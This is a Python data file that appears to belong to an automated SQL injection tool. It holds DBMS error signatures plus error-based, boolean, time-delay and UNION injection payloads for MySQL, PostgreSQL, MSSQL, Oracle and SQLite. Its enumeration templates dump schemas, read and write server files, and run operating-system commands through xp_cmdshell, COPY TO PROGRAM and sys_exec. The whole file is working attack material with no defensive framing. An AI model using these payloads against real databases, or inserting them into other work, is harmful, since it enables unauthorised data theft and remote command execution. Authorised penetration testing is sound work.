ERROR_SIGS = {
    "MySQL": [
        "You have an error in your SQL syntax",
        "mysql_fetch_assoc", "mysql_num_rows", "mysql_result",
        "MySqlException", "Warning: mysql_", "mysqli_",
        "supplied argument is not a valid MySQL",
    ],
    "PostgreSQL": [
        "PSQLException", "PostgreSQL query failed",
        "pg_query()", "pg_exec()", "unterminated quoted string",
        "invalid input syntax for type", "ERROR:  syntax error",
    ],
    "MSSQL": [
        "Microsoft OLE DB Provider", "ODBC SQL Server Driver",
        "SqlException", "Unclosed quotation mark",
        "Convert.to.Int32", "System.Data.SqlClient",
        "Incorrect syntax near",
    ],
    "Oracle": [
        "ORA-00933", "ORA-00921", "ORA-01756", "ORA-00936",
        "ORA-00942", "ORA-01031", "oracle.jdbc", "Oracle.DataAccess",
    ],
    "SQLite": [
        "SQLite/JDBCDriver", "SQLiteException", "SQLite error",
        "sqlite3.OperationalError", "no such column",
        "unrecognized token", "syntax error",
    ],
    "DB2": ["SQLSTATE", "COM.ibm.db2", "DB2 SQL error"],
    "Firebird": ["Dynamic SQL Error", "isql.firebird"],
}

ERROR_PAYLOADS = ["'", '"', "')", "'-- ", "'-- -", "';-- "]

BOOL_TRUE  = "' AND '1'='1'-- "
BOOL_FALSE = "' AND '1'='2'-- "

TIME_PAYLOADS = {
    "MySQL":      "' AND SLEEP({t})-- -",
    "PostgreSQL": "'; SELECT pg_sleep({t})-- -",
    "MSSQL":      "'; WAITFOR DELAY '0:0:{t}'-- -",
    "Oracle":     "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',{t}) IS NULL-- -",
}

FINGERPRINT_QUERIES = {
    "MySQL":      ["SELECT @@version", "SELECT version()"],
    "PostgreSQL": ["SELECT version()"],
    "MSSQL":      ["SELECT @@version"],
    "Oracle":     ["SELECT banner FROM v$version WHERE ROWNUM=1"],
    "SQLite":     ["SELECT sqlite_version()"],
}

# UNION payloads: prefix = "'", suffix = "-- "
UNION_ORDER = "' ORDER BY {n}{suffix}"
UNION_NULLS = "' UNION SELECT {nulls}{suffix}"
UNION_NUMS = "' UNION SELECT {nums}{suffix}"
UNION_MARKERS = "' UNION SELECT {markers}{suffix}"
UNION_MARKERS_STR = "' UNION SELECT {markers_str}{suffix}"

# Enumeration per DB (each entry = payload middle only, prefix/suffix added)
ENUM = {
    "MySQL": {
        "version":      "' UNION SELECT @@version{suffix}",
        "current_db":   "' UNION SELECT database(){suffix}",
        "current_user": "' UNION SELECT user(){suffix}",
        "dbs":          "' UNION SELECT schema_name FROM information_schema.schemata{suffix}",
        "tables":       "' UNION SELECT table_name FROM information_schema.tables WHERE table_schema='{db}'{suffix}",
        "columns":      "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='{table}'{suffix}",
        "file_read":    "' UNION SELECT LOAD_FILE('{path}'){suffix}",
        "file_write":   "' UNION SELECT '{content}' INTO OUTFILE '{path}'{suffix}",
        "os_cmd":       "'; SELECT sys_exec('{cmd}'){suffix}",
    },
    "PostgreSQL": {
        "version":      "' UNION SELECT version(){suffix}",
        "current_db":   "' UNION SELECT current_database(){suffix}",
        "current_user": "' UNION SELECT current_user{suffix}",
        "dbs":          "' UNION SELECT datname FROM pg_database{suffix}",
        "tables":       "' UNION SELECT tablename FROM pg_tables WHERE schemaname='public'{suffix}",
        "columns":      "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='{table}'{suffix}",
        "file_read":    "' UNION SELECT pg_read_file('{path}'){suffix}",
        "os_cmd":       "'; COPY (SELECT '') TO PROGRAM '{cmd}'{suffix}",
    },
    "MSSQL": {
        "version":      "' UNION SELECT @@version{suffix}",
        "current_db":   "' UNION SELECT db_name(){suffix}",
        "current_user": "' UNION SELECT system_user{suffix}",
        "dbs":          "' UNION SELECT name FROM master..sysdatabases{suffix}",
        "tables":       "' UNION SELECT name FROM {db}..sysobjects WHERE xtype='U'{suffix}",
        "columns":      "' UNION SELECT name FROM syscolumns WHERE id=OBJECT_ID('{table}'){suffix}",
        "os_cmd":       "'; EXEC xp_cmdshell '{cmd}'{suffix}",
    },
    "SQLite": {
        "version":      "' UNION SELECT sqlite_version(){suffix}",
        "dbs":          "' UNION SELECT name FROM sqlite_master WHERE type='table'{suffix}",
        "tables":       "' UNION SELECT name FROM sqlite_master WHERE type='table'{suffix}",
        "columns":      "' UNION SELECT sql FROM sqlite_master WHERE name='{table}'{suffix}",
    },
}
